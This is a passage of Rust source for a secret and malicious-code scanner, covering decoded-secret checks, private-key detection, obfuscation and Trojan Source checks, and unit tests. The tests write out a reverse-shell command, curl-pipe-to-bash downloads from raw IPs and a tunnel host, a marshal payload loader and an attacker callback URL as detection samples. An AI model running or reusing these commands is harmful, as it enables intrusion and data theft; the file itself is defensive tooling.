                }
                let confidence = if id == "Crypto Mining" && !is_strong_mining_indicator(line, m.start(), m.end()) {
                    confidence.min(MINING_REVIEW_CONFIDENCE * file_context.multiplier())
                } else {
                    confidence
                };
                hits.push((id.as_str(), m.as_str(), confidence));
            }
        }
        hits
    }

    fn check_decoded_secrets(
        &self,
        source: &SourceFile<'_>,
        decoded: &str,
        encoding: &str,
        line_number: usize,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) -> Vec<String> {
        let suppressed = source.flags.is_suppressed(line_number);
        let is_comment = source.flags.is_comment(line_number);
        let mut found = Vec::new();
        let mut keys = AnalysisResult::new();
        let has_private_key = self.check_private_keys(
            decoded,
            &line_index(decoded),
            None,
            source.file_path,
            source.file_context,
            seen,
            &mut keys,
        );
        for mut finding in keys.findings {
            let encrypted = finding.description.ends_with("(encrypted)");
            finding.description = format!(
                "Secret 'Private Key' hidden in {} encoding{}",
                encoding,
                if encrypted { " (encrypted)" } else { "" }
            );
            finding.line = line_number;
            found.push(finding.match_content.clone());
            if suppressed {
                result.suppressed.push(finding);
            } else {
                result.findings.push(finding);
            }
        }
        for decoded_line in decoded.lines() {
            for (id, matched, confidence) in
                self.match_secrets(decoded_line, source.file_context, is_comment, false, has_private_key)
            {
                found.push(matched.to_string());
                Self::record(
                    result,
                    seen,
                    Finding {
                        description: format!("Secret '{}' hidden in {} encoding", id, encoding),
                        finding_type: id.to_string(),
                        file: source.file_path.to_string(),
                        match_content: matched.to_string(),
                        confidence,
                        file_context: source.file_context,
                        line: line_number,
                    },
                    suppressed && rule_kind(id) != RuleKind::Indicator,
                );
            }
        }
        found
    }

    #[allow(clippy::too_many_arguments)]
    fn check_suspicious_patterns(
        &self,
        line: &str,
        line_number: usize,
        file_path: &str,
        file_kind: FileKind,
        extension: &str,
        file_context: FileContext,
        long_line: bool,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        let Some(code) = executable_part(line) else {
            return;
        };
        for (id, re) in &self.suspicious_patterns {
            if suspicious_rule_applies(id, file_kind, extension) {
                self.scan_rule(id, re, code, line_number, file_path, file_context, long_line, seen, result);
            }
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn check_continued_command(
        &self,
        command: &str,
        line_number: usize,
        file_path: &str,
        file_kind: FileKind,
        extension: &str,
        file_context: FileContext,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        let shell_like = matches!(file_kind, FileKind::Script | FileKind::CiConfig | FileKind::DeployConfig);
        if !shell_like || !suspicious_rule_applies(CONTINUED_COMMAND_RULE, file_kind, extension) {
            return;
        }
        let Some(code) = executable_part(command) else {
            return;
        };
        let rule = self.suspicious_patterns.iter().find(|(id, _)| id == CONTINUED_COMMAND_RULE);
        if let Some((id, re)) = rule {
            self.scan_rule(id, re, code, line_number, file_path, file_context, false, seen, result);
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn scan_rule(
        &self,
        id: &str,
        re: &Regex,
        code: &str,
        line_number: usize,
        file_path: &str,
        file_context: FileContext,
        long_line: bool,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        let limit = if long_line { long_line_span_limit(id) } else { None };
        for m in bounded_matches(re, code, limit) {
            if is_logged_text(code, m.start()) {
                continue;
            }
            let tail = code.get(m.end()..).unwrap_or("");
            let Some(confidence) = self.score_suspicious(id, m.as_str(), tail, code, file_path, file_context) else {
                continue;
            };
            let match_content = if long_line {
                truncate(m.as_str(), MAX_MATCH_CONTENT).to_string()
            } else if TAIL_EVIDENCE_RULES.contains(&id) {
                format!("{}{}", m.as_str(), truncate(command_tail(tail), COMMAND_TAIL_EVIDENCE))
                    .trim_end()
                    .to_string()
            } else {
                m.as_str().to_string()
            };
            Self::push_finding(
                result,
                seen,
                Finding {
                    description: format!("Comando suspeito: '{}'", id),
                    finding_type: id.to_string(),
                    file: file_path.to_string(),
                    match_content,
                    confidence,
                    file_context,
                    line: line_number,
                },
            );
        }
    }

    fn score_suspicious(
        &self,
        rule_id: &str,
        matched: &str,
        tail: &str,
        line: &str,
        file_path: &str,
        file_context: FileContext,
    ) -> Option<f64> {
        let base = get_base_confidence(rule_id);
        let multiplier = file_context.multiplier();
        let scaled = |value: f64| {
            let adjusted = value * multiplier;
            let floored = if value >= REPORT_LEVEL_CONFIDENCE && multiplier < 1.0 {
                adjusted.max(BEHAVIOR_CONTEXT_FLOOR)
            } else {
                adjusted
            };
            Some(floored.clamp(0.0, 1.0))
        };
        let file_name = file_path.rsplit(['/', '\\']).next().unwrap_or(file_path).to_ascii_lowercase();
        let install_hook = INSTALL_HOOK_FILES.contains(&file_name.as_str());
        match rule_id {
            "Remote Script Execution" => {
                if is_shell_pipe(matched)
                    && !pipes_download_into_interpreter(&format!("{}{}", matched, pipeline_rest(tail)))
                {
                    return None;
                }
                scaled(self.remote_source_confidence(matched, tail, install_hook, base)?)
            }
            "LOLBin Remote Execution" => {
                let lower = matched.to_ascii_lowercase();
                if ["mshta", "regsvr32", "rundll32"].iter().any(|tool| lower.starts_with(tool)) {
                    scaled(base)
                } else {
                    scaled(self.remote_source_confidence(matched, tail, install_hook, base)?)
                }
            }
            "Crontab Injection" => scaled(if matched.contains("/etc/cron.") { REVIEW_LEVEL_CONFIDENCE } else { base }),
            "Paste Service C2" => scaled(REVIEW_LEVEL_CONFIDENCE),
            "Suspicious Command" => {
                let mut targets = self
                    .dev_tcp_regex
                    .captures_iter(line)
                    .filter_map(|caps| caps.get(2).map(|target| target.as_str()))
                    .peekable();
                let local_only =
                    |target: &str| !target.starts_with(['$', '{', '`']) && is_local_host(target);
                if targets.peek().is_some() && targets.all(local_only) {
                    return None;
                }
                scaled(base)
            }
            "Unsafe Deserialization" => {
                let lower = matched.to_ascii_lowercase();
                let network_source = ["requests.", "urllib", "urlopen", ".recv(", "request.", "$_"]
                    .iter()
                    .any(|source| lower.contains(source));
                if network_source {
                    scaled(base)
                } else if self.embedded_blob_regex.is_match(line) {
                    scaled(EMBEDDED_PAYLOAD_CONFIDENCE)
                } else {
                    scaled(0.45)
                }
            }
            "Docker Socket Mount" => scaled(REVIEW_LEVEL_CONFIDENCE),
            _ => scaled(base),
        }
    }

    fn remote_source_confidence(&self, matched: &str, tail: &str, install_hook: bool, base: f64) -> Option<f64> {
        let mut urls: Vec<&str> = self.url_regex.find_iter(matched).map(|found| found.as_str()).collect();
        if urls.is_empty() {
            let nearby = truncate(tail, NEARBY_URL_WINDOW);
            urls.extend(self.url_regex.find_iter(nearby).map(|found| found.as_str()));
        }
        if urls.is_empty() {
            return Some(if install_hook { base } else { 0.45 });
        }
        let untrusted: Vec<&str> = urls.into_iter().filter(|url| !is_trusted_installer_url(url)).collect();
        if untrusted.is_empty() {
            return None;
        }
        if install_hook {
            return Some(HOSTILE_SOURCE_CONFIDENCE);
        }
        let hostile = untrusted.iter().any(|url| {
            let host = url_host(url);
            !is_private_network_host(host) && (is_plain_http(url) || is_suspicious_host(host))
        });
        Some(if hostile { HOSTILE_SOURCE_CONFIDENCE } else { REVIEW_LEVEL_CONFIDENCE })
    }

    fn check_js_signals(
        &self,
        line: &str,
        line_number: usize,
        file_path: &str,
        file_context: FileContext,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for (keyword, re) in &self.js_signals {
            if re.is_match(line) {
                let confidence = (get_base_confidence("Suspicious JS Keyword") * file_context.multiplier()).clamp(0.0, 1.0);
                Self::push_finding(
                    result,
                    seen,
                    Finding {
                        description: format!("Suspicious JS keyword '{}'", keyword),
                        finding_type: "Suspicious JS Keyword".to_string(),
                        file: file_path.to_string(),
                        match_content: keyword.clone(),
                        confidence,
                        file_context,
                        line: line_number,
                    },
                );
            }
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn check_private_keys(
        &self,
        content: &str,
        starts: &[usize],
        flags: Option<&LineFlags>,
        file_path: &str,
        file_context: FileContext,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) -> bool {
        let mut found = false;
        for m in self.private_key_regex.find_iter(content).take(MAX_KEY_CANDIDATES) {
            let line_number = line_of(starts, m.start());
            let suppressed = flags.is_some_and(|known| known.is_suppressed(line_number));
            let tail = content.get(m.end()..).unwrap_or("");
            let window = truncate(tail, 16_384);
            let (body_raw, terminated) = match window.find("-----END") {
                Some(end) => (&window[..end], true),
                None => (window, false),
            };
            let encrypted = m.as_str().contains("ENCRYPTED") || body_raw.contains("ENCRYPTED");
            let body: String = body_raw
                .lines()
                .filter(|l| !l.contains(':'))
                .collect::<Vec<_>>()
                .join("")
                .replace("\\n", "")
                .replace("\\r", "")
                .chars()
                .filter(|c| !c.is_whitespace() && !matches!(c, '"' | '\'' | '+' | ',' | '\\' | '`'))
                .collect();
            let base64_chars = body
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '='))
                .count();
            let min_body = if terminated && COMPACT_KEY_PREFIXES.iter().any(|prefix| body.starts_with(prefix)) {
                COMPACT_KEY_MIN_BODY
            } else {
                PRIVATE_KEY_MIN_BODY
            };
            if base64_chars < min_body || (!terminated && base64_chars < 300) {
                continue;
            }
            if is_placeholder_key_body(truncate(&body, 256)) {
                continue;
            }
            found = true;
            let base = if encrypted { 0.6 } else { get_base_confidence("Private Key") };
            let confidence = (base * file_context.multiplier()).clamp(0.0, 1.0);
            let description = if encrypted {
                "Possible exposed secret 'Private Key' (encrypted)".to_string()
            } else {
                "Possible exposed secret 'Private Key'".to_string()
            };
            Self::record(
                result,
                seen,
                Finding {
                    description,
                    finding_type: "Private Key".to_string(),
                    file: file_path.to_string(),
                    match_content: format!("{}{}", m.as_str(), truncate(&body, 48)),
                    confidence,
                    file_context,
                    line: line_number,
                },
                suppressed,
            );
        }
        found
    }

    fn check_invisible_characters(
        &self,
        content: &str,
        starts: &[usize],
        file_path: &str,
        extension: &str,
        file_context: FileContext,
        result: &mut AnalysisResult,
    ) {
        if !is_code_extension(extension) {
            return;
        }
        let mut bidi_reported = false;
        let mut zero_width_reported = false;
        let mut previous: Option<char> = None;
        let mut chars = content.char_indices().peekable();
        while let Some((offset, c)) = chars.next() {
            if bidi_reported && zero_width_reported {
                break;
            }
            let code = u32::from(c);
            let is_bidi = matches!(code, 0x202A..=0x202E | 0x2066..=0x2069);
            let is_zero_width = matches!(code, 0x200B | 0x200C | 0x200D | 0x2060) || (code == 0xFEFF && offset > 0);
            let is_override = matches!(code, 0x202D | 0x202E);
            if is_bidi && !bidi_reported && (is_override || !has_rtl_neighbor(content, offset)) {
                bidi_reported = true;
                result.findings.push(Finding {
                    description: "Bidirectional control character can reorder source code (Trojan Source)".to_string(),
                    finding_type: "Trojan Source".to_string(),
                    file: file_path.to_string(),
                    match_content: format!("U+{:04X}", code),
                    confidence: (get_base_confidence("Trojan Source") * file_context.multiplier()).clamp(0.0, 1.0),
                    file_context,
                    line: line_of(starts, offset),
                });
            } else if is_zero_width && !zero_width_reported {
                let next = chars.peek().map(|(_, following)| *following);
                let hidden_in_word = matches!(previous, Some(p) if p.is_ascii_alphanumeric() || p == '_')
                    && matches!(next, Some(n) if n.is_ascii_alphanumeric() || n == '_');
                if hidden_in_word {
                    zero_width_reported = true;
                    result.findings.push(Finding {
                        description: "Zero-width character hidden inside an identifier or string".to_string(),
                        finding_type: "Invisible Whitespace".to_string(),
                        file: file_path.to_string(),
                        match_content: format!("U+{:04X}", code),
                        confidence: (get_base_confidence("Invisible Whitespace") * file_context.multiplier())
                            .clamp(0.0, 1.0),
                        file_context,
                        line: line_of(starts, offset),
                    });
                }
            }
            previous = Some(c);
        }
    }

    fn check_obfuscation(
        &self,
        content: &str,
        starts: &[usize],
        file_path: &str,
        file_context: FileContext,
        result: &mut AnalysisResult,
    ) {
        if let Some(m) = self.packer_regex.find(content) {
            result.findings.push(Finding {
                description: "Packed JavaScript (eval(function(p,a,c,k,e,...)))".to_string(),
                finding_type: "Obfuscated JavaScript".to_string(),
                file: file_path.to_string(),
                match_content: m.as_str().to_string(),
                confidence: (0.8 * file_context.multiplier()).clamp(0.0, 1.0),
                file_context,
                line: line_of(starts, m.start()),
            });
            return;
        }
        let mut identifiers: HashSet<&str> = HashSet::new();
        let mut first_offset: Option<usize> = None;
        for m in self.obfuscated_identifier_regex.find_iter(content) {
            first_offset.get_or_insert(m.start());
            identifiers.insert(m.as_str());
        }
        if identifiers.len() >= OBFUSCATED_IDENTIFIER_THRESHOLD {
            result.findings.push(Finding {
                description: format!("Obfuscator-style identifiers ({} distinct _0x names)", identifiers.len()),
                finding_type: "Obfuscated JavaScript".to_string(),
                file: file_path.to_string(),
                match_content: format!("{} _0x identifiers", identifiers.len()),
                confidence: (get_base_confidence("Obfuscated JavaScript") * file_context.multiplier()).clamp(0.0, 1.0),
                file_context,
                line: line_of(starts, first_offset.unwrap_or(0)),
            });
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn check_high_entropy_strings(
        &self,
        source: &SourceFile<'_>,
        extension: &str,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        if !matches!(extension, "js" | "mjs" | "cjs" | "ts" | "py" | "env" | "json" | "xml" | "yaml" | "yml") {
            return;
        }
        let mut noise_line: Option<(usize, bool)> = None;
        for caps in self.long_string_regex.captures_iter(source.content) {
            let Some(matched) = caps.get(1) else {
                continue;
            };
            let value = matched.as_str();
            let entropy = calculate_entropy(value);
            if entropy <= 5.2 || longest_sequential_run(value) >= 6 || is_placeholder_body(value) {
                continue;
            }
            let line_number = line_of(source.starts, matched.start());
            let noisy = match noise_line {
                Some((cached, verdict)) if cached == line_number => verdict,
                _ => {
                    let line = line_text(source.content, source.starts, line_number).to_ascii_lowercase();
                    let verdict = line.contains("integrity")
                        || line.contains("sha512-")
                        || line.contains("sha384-")
                        || line.contains("sha256-")
                        || line.contains("base64,")
                        || line.contains("sourcemappingurl");
                    noise_line = Some((line_number, verdict));
                    verdict
                }
            };
            if noisy {
                continue;
            }
            let raw_confidence = ((entropy - 5.2) / 2.0 + 0.3).min(0.85);
            Self::record(
                result,
                seen,
                Finding {
                    description: format!("High entropy string ({:.2})", entropy),
                    finding_type: "High Entropy String".to_string(),
                    file: source.file_path.to_string(),
                    match_content: value.to_string(),
                    confidence: (raw_confidence * source.file_context.multiplier()).clamp(0.0, 1.0),
                    file_context: source.file_context,
                    line: line_number,
                },
                source.flags.is_suppressed(line_number),
            );
        }
    }

    fn check_base64_iocs(
        &self,
        source: &SourceFile<'_>,
        existing_iocs: &mut HashSet<String>,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for caps in self.base64_regex.captures_iter(source.content) {
            let Some(m) = caps.get(1) else {
                continue;
            };
            let mut prefix_start = m.start().saturating_sub(64);
            while prefix_start > 0 && !source.content.is_char_boundary(prefix_start) {
                prefix_start -= 1;
            }
            if is_benign_base64_context(source.content.get(prefix_start..m.start()).unwrap_or("")) {
                continue;
            }
            let line_number = line_of(source.starts, m.start());
            let mut layer = m.as_str().to_string();
            for _ in 0..MAX_DECODE_DEPTH {
                let Some(decoded) = decode_base64_text(&layer) else {
                    break;
                };
                let secrets = self.check_decoded_secrets(source, &decoded, "Base64", line_number, seen, result);
                for url_match in self.url_regex.find_iter(&decoded) {
                    let url = url_match.as_str();
                    if secrets.iter().any(|s| s.contains(url) || url.contains(s.as_str())) {
                        continue;
                    }
                    let encoding = ("Base64", "Hidden IOC (Base64)", 0.70);
                    self.push_hidden_ioc(source, url, encoding, line_number, existing_iocs, seen, result);
                }
                let Some(next) = next_encoded_layer(&decoded) else {
                    break;
                };
                layer = next.to_string();
            }
        }
    }

    fn check_hex_secrets(
        &self,
        source: &SourceFile<'_>,
        existing_iocs: &mut HashSet<String>,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for caps in self.hex_regex.captures_iter(source.content) {
            let Some(m) = caps.get(1).or_else(|| caps.get(2)) else {
                continue;
            };
            let raw = m.as_str().replace("\\x", "");
            if raw.len() % 2 != 0 || !raw.is_ascii() {
                continue;
            }
            let bytes: Result<Vec<u8>, _> = raw
                .as_bytes()
                .chunks(2)
                .map(|pair| u8::from_str_radix(std::str::from_utf8(pair).unwrap_or(""), 16))
                .collect();
            let Ok(bytes) = bytes else {
                continue;
            };
            let Ok(decoded) = String::from_utf8(bytes) else {
                continue;
            };
            let line_number = line_of(source.starts, m.start());
            let secrets = self.check_decoded_secrets(source, &decoded, "hex", line_number, seen, result);
            for url_match in self.url_regex.find_iter(&decoded) {
                let url = url_match.as_str();
                if secrets.iter().any(|s| s.contains(url) || url.contains(s.as_str())) {
                    continue;
                }
                let encoding = ("hex", "Hidden IOC (Hex)", 0.75);
                self.push_hidden_ioc(source, url, encoding, line_number, existing_iocs, seen, result);
            }
        }
    }

    fn check_url_encoded_secrets(
        &self,
        source: &SourceFile<'_>,
        existing_iocs: &mut HashSet<String>,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for m in self.url_encoded_regex.find_iter(source.content) {
            let encoded = m.as_str();
            let mut decoded = String::with_capacity(encoded.len());
            let mut chars = encoded.chars().peekable();
            while let Some(c) = chars.next() {
                if c != '%' {
                    decoded.push(c);
                    continue;
                }
                let hex: String = chars.by_ref().take(2).collect();
                match u8::from_str_radix(&hex, 16) {
                    Ok(byte) if hex.len() == 2 && byte.is_ascii() && !byte.is_ascii_control() => {
                        decoded.push(byte as char)
                    }
                    _ => {
                        decoded.push('%');
                        decoded.push_str(&hex);
                    }
                }
            }
            let line_number = line_of(source.starts, m.start());
            for url_match in self.url_regex.find_iter(&decoded) {
                let url = url_match.as_str();
                let clean = sanitize_ioc(url);
                if is_public_ioc(url) && existing_iocs.insert(clean.clone()) {
                    result.iocs.push(Ioc {
                        ioc: clean,
                        source_file: source.file_path.to_string(),
                    });
                }
            }
            if source.flags.is_comment(line_number) {
                continue;
            }
            let Some(credentials) = parse_url_credentials(&decoded) else {
                continue;
            };
            if credentials.password.is_empty()
                || is_variable_reference(credentials.password)
                || is_variable_reference(credentials.user)
                || is_placeholder_value(credentials.password)
            {
                continue;
            }
            let confidence = if is_weak_password(credentials.password) || is_local_host(credentials.host) {
                0.4
            } else {
                0.85
            };
            let scheme = decoded.split("://").next().unwrap_or("");
            let description = format!(
                "URL-encoded connection string: {}://{}:***@{}",
                scheme,
                truncate(credentials.user, 32),
                truncate(credentials.host, 64)
            );
            Self::record(
                result,
                seen,
                Finding {
                    description,
                    finding_type: "Hidden IOC (URL Encoded)".to_string(),
                    file: source.file_path.to_string(),
                    match_content: decoded.clone(),
                    confidence: (confidence * source.file_context.multiplier()).clamp(0.0, 1.0),
                    file_context: source.file_context,
                    line: line_number,
                },
                source.flags.is_suppressed(line_number),
            );
        }
    }

    fn check_char_array_secrets(
        &self,
        source: &SourceFile<'_>,
        existing_iocs: &mut HashSet<String>,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for caps in self.char_array_regex.captures_iter(source.content) {
            let Some(m) = caps.get(1) else {
                continue;
            };
            let parsed: Vec<Option<u8>> = m
                .as_str()
                .split(',')
                .map(|s| s.trim().parse::<u32>().ok().and_then(|n| u8::try_from(n).ok()))
                .collect();
            if parsed.iter().any(|b| b.is_none()) {
                continue;
            }
            let bytes: Vec<u8> = parsed.into_iter().flatten().collect();
            if !bytes.iter().all(|&b| (32..=126).contains(&b)) {
                continue;
            }
            let decoded = String::from_utf8_lossy(&bytes).to_string();
            let line_number = line_of(source.starts, m.start());
            let secrets = self.check_decoded_secrets(source, &decoded, "char array", line_number, seen, result);
            for url_match in self.url_regex.find_iter(&decoded) {
                let url = url_match.as_str();
                if secrets.iter().any(|s| s.contains(url) || url.contains(s.as_str())) {
                    continue;
                }
                let encoding = ("char array", "Hidden IOC (Char Array)", 0.80);
                self.push_hidden_ioc(source, url, encoding, line_number, existing_iocs, seen, result);
            }
        }
    }

    fn extract_urls(
        &self,
        content: &str,
        file_path: &str,
        existing_iocs: &mut HashSet<String>,
        result: &mut AnalysisResult,
    ) {
        for url_match in self.url_regex.find_iter(content) {
            let url = url_match.as_str();
            if is_public_ioc(url) && existing_iocs.insert(sanitize_ioc(url)) {
                result.iocs.push(Ioc {
                    ioc: sanitize_ioc(url),
                    source_file: file_path.to_string(),
                });
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::validators::{base62_checksum, crc32};

    fn github_token(random: &str) -> String {
        format!("ghp_{}{}", random, base62_checksum(crc32(random.as_bytes())))
    }

    fn test_analyzer() -> Result<SecretAnalyzer, AnalyzerError> {
        let rules = vec![
            (
                "AWS Key".to_string(),
                r"\b(AKIA|ASIA)[A-Z0-9]{16}\b".to_string(),
            ),
            ("GitHub Token".to_string(), r"\bghp_[a-zA-Z0-9]{36}\b".to_string()),
            (
                "Generic API Key".to_string(),
                r#"(?i)api[_\-]?key\s*[:=]\s*['"][a-zA-Z0-9_\-]{20,}['"]"#.to_string(),
            ),
            (
                "Database Connection String".to_string(),
                r"(?i)(postgres(ql)?|mysql|mongodb)://[^\s:]+:[^\s@]+@[^\s]+".to_string(),
            ),
        ];
        let suspicious = vec![
            (
                "Reverse Shell".to_string(),
                r"(?i)bash\s+-i\s+>&\s+/dev/tcp".to_string(),
            ),
            (
                "Remote Script Execution".to_string(),
                r"(curl|wget)\s+[^|;]+\|\s*(sudo\s+)?(bash|sh)".to_string(),
            ),
            (
                "Unsafe Deserialization".to_string(),
                r"(?:pickle|marshal)\.loads?\s*\(\s*(?:base64\.|zlib\.|request\.(?:data|body))".to_string(),
            ),
        ];
        SecretAnalyzer::new(rules, suspicious)
    }

    fn types(result: &AnalysisResult) -> Vec<&str> {
        result.findings.iter().map(|f| f.finding_type.as_str()).collect()
    }

    #[test]
    fn test_detect_aws_key() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content(concat!("aws_key = 'AKIA", "Z7QM4KXV2HJD5NPR'"), "src/config.py", "config.py");
        assert_eq!(types(&result), vec!["AWS Key"]);
        assert_eq!(result.findings[0].line, 1);
        Ok(())
    }

    #[test]
    fn test_aws_example_key_ignored() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content("aws_key = 'AKIAIOSFODNN7EXAMPLE'", "src/config.py", "config.py");
        assert!(result.findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_detect_github_token_verified() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = format!("x = 1\ntoken = '{}'", github_token("Zx81kQm2Lp0aRtY7vWn3Hc5Jd9Fg6B"));
        let result = analyzer.analyze_content(&content, "tests/test_auth.py", "test_auth.py");
        assert_eq!(types(&result), vec!["GitHub Token"]);
        assert!(result.findings[0].confidence >= 0.85);
        assert_eq!(result.findings[0].line, 2);
        Ok(())
    }

    #[test]
    fn test_github_token_bad_checksum_ignored() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content(concat!("token = 'ghp_", "ABCDEFGHIJKLMNOPQRSTUVWXYZ012345abcd'"), "src/auth.py", "auth.py");
        assert!(result.findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_test_file_lower_confidence() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = concat!("aws_key = 'AKIA", "Z7QM4KXV2HJD5NPR'");
        let prod = analyzer.analyze_content(content, "src/config.py", "config.py");
        let test = analyzer.analyze_content(content, "tests/test_config.py", "test_config.py");
        assert!(prod.findings[0].confidence > test.findings[0].confidence);
        Ok(())
    }

    #[test]
    fn test_generic_key_filters_identifiers_and_placeholders() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let noisy = "api_key = 'AWS_SECRET_ACCESS_KEY_NAME'\napi_key = 'your-api-key-goes-here-now'\napi_key = 'xxxxxxxxxxxxxxxxxxxxxxxx'";
        assert!(analyzer.analyze_content(noisy, "src/a.py", "a.py").findings.is_empty());
        let real = analyzer.analyze_content(concat!("api_key = 'k3J9xQ2m", "Z8vB7nL4pW6tR1yH5'"), "src/a.py", "a.py");
        assert_eq!(types(&real), vec!["Generic API Key"]);
        Ok(())
    }

    #[test]
    fn test_connection_string_dev_defaults_ignored() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let dev = analyzer.analyze_content("url = 'postgres://postgres:postgres@db:5432/app'", "src/a.py", "a.py");
        assert!(dev.findings.is_empty());
        let real = analyzer.analyze_content(concat!("url = 'postgres://svc:Xk9m", "P2vL8qR4wZ@db.prod.acme-corp.net:5432/app'"), "src/a.py", "a.py");
        assert_eq!(types(&real), vec!["Database Connection String"]);
        Ok(())
    }

    #[test]
    fn test_connection_dedup_ignores_rule_order() -> Result<(), AnalyzerError> {
        let connection = (
            "Database Connection String".to_string(),
            r"(?i)(postgres(ql)?|mysql|mongodb)://[^\s:]+:[^\s@]+@[^\s]+".to_string(),
        );
        let url_password = (
            "Password in URL".to_string(),
            r"[a-zA-Z][a-zA-Z0-9+.-]*://[^\s/:]+:[^\s/@]{8,}@[^\s]+".to_string(),
        );
        let line = concat!("url = 'mysql://svc:Xk9m", "P2vL8qR4wZ@db.prod.acme-corp.net:3306/app'");
        for rules in [
            vec![connection.clone(), url_password.clone()],
            vec![url_password.clone(), connection.clone()],
        ] {
            let analyzer = SecretAnalyzer::new(rules, Vec::new())?;
            let result = analyzer.analyze_content(line, "src/a.py", "a.py");
            assert_eq!(types(&result), vec!["Database Connection String"]);
        }
        Ok(())
    }

    #[test]
    fn test_suppression_marker() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content(concat!("aws_key = 'AKIA", "Z7QM4KXV2HJD5NPR'  # threatdeflect:ignore"), "src/config.py", "config.py");
        assert!(result.findings.is_empty());
        Ok(())
    }

    #[test]
    fn test_url_extraction() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content("callback = 'http://evil.attacker.com/steal?data=1'", "src/app.py", "app.py");
        assert!(!result.iocs.is_empty());
        assert!(result.iocs[0].ioc.contains("evil.attacker.com"));
        Ok(())
    }

    #[test]
    fn test_skip_localhost() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let result = analyzer.analyze_content("url = 'http://localhost:8080/api'", "src/app.py", "app.py");
        assert!(result.iocs.is_empty());
        Ok(())
    }

    #[test]
    fn test_suspicious_command_only_in_scripts() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let content = "os.system('bash -i >& /dev/tcp/45.33.32.156/4444 0>&1')";
        let script = analyzer.analyze_content(content, "src/exploit.py", "exploit.py");
        assert!(types(&script).contains(&"Reverse Shell"));
        let data = analyzer.analyze_content(content, "data/payloads.json", "payloads.json");
        assert!(!types(&data).contains(&"Reverse Shell"));
        Ok(())
    }

    #[test]
    fn test_trusted_installer_ignored() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let trusted = analyzer.analyze_content("RUN curl -LsSf https://astral.sh/uv/install.sh | sh", "Dockerfile", "Dockerfile");
        assert!(trusted.findings.is_empty());
        let unknown = analyzer.analyze_content("curl -s http://185.220.101.4/x.sh | bash", "install.sh", "install.sh");
        assert_eq!(types(&unknown), vec!["Remote Script Execution"]);
        Ok(())
    }

    #[test]
    fn test_remote_script_source_scoring() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let vendor = analyzer.analyze_content(
            "RUN curl -sSf https://raw.githubusercontent.com/acme/tool/master/install.sh | bash",
            "Dockerfile",
            "Dockerfile",
        );
        assert!(vendor.findings.iter().all(|f| f.confidence < 0.6));
        let tunnel = analyzer.analyze_content(
            "curl -s https://abc.trycloudflare.com/p.sh | bash",
            "scripts/setup.sh",
            "setup.sh",
        );
        assert!(tunnel.findings.iter().any(|f| f.confidence >= 0.85));
        let hook = analyzer.analyze_content(
            "os.system('curl -s https://cdn.example-tools.com/a.sh | sh')",
            "setup.py",
            "setup.py",
        );
        assert!(hook.findings.iter().any(|f| f.confidence >= 0.85));
        Ok(())
    }

    #[test]
    fn test_deserialization_needs_payload_or_network() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let cache = analyzer.analyze_content(
            "return pickle.loads(base64.b64decode(value.encode()))",
            "app/cache.py",
            "cache.py",
        );
        assert!(cache.findings.iter().all(|f| f.confidence < 0.6));
        let payload = analyzer.analyze_content(
            "exec(marshal.loads(zlib.decompress(base64.b64decode('eJzLSM3JyVcozy/KSQEAGgQEXUFBQUFBQUFBQUFBQUFBQUFBQUFB'))))",
            "app/loader.py",
            "loader.py",
        );
        assert!(payload.findings.iter().any(|f| f.confidence >= 0.8));
        let network = analyzer.analyze_content("obj = pickle.loads(request.data)", "app/api.py", "api.py");
        assert!(network.findings.iter().any(|f| f.confidence >= 0.6));
        Ok(())
    }

    #[test]
    fn test_private_key_requires_body() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let header_only = concat!("if line.startswith('-----BEGIN RSA ", "PRIVATE KEY-----'):\n    parse(line)");
        assert!(analyzer.analyze_content(header_only, "src/pem.py", "pem.py").findings.is_empty());
        let body: String = (0..20)
            .map(|i| format!("MIIEow{:02}IBAAKCAQEA3x8Kq9Lm2Np4Rs6Tu8Vw0Xy2Za4Bc6De8Fg0Hi2Jk4Lm6No8\n", i))
            .collect();
        let key = format!(concat!("-----BEGIN RSA ", "PRIVATE KEY-----\n{}-----END RSA PRIVATE KEY-----\n"), body);
        let result = analyzer.analyze_content(&key, "deploy/id_rsa", "id_rsa");
        assert_eq!(types(&result), vec!["Private Key"]);
        Ok(())
    }

    #[test]
    fn test_trojan_source_and_emoji() -> Result<(), AnalyzerError> {
        let analyzer = test_analyzer()?;
        let trojan = "access_level = \"user\u{202E} \u{2066}// Check if admin\u{2069} \u{2066}\"";
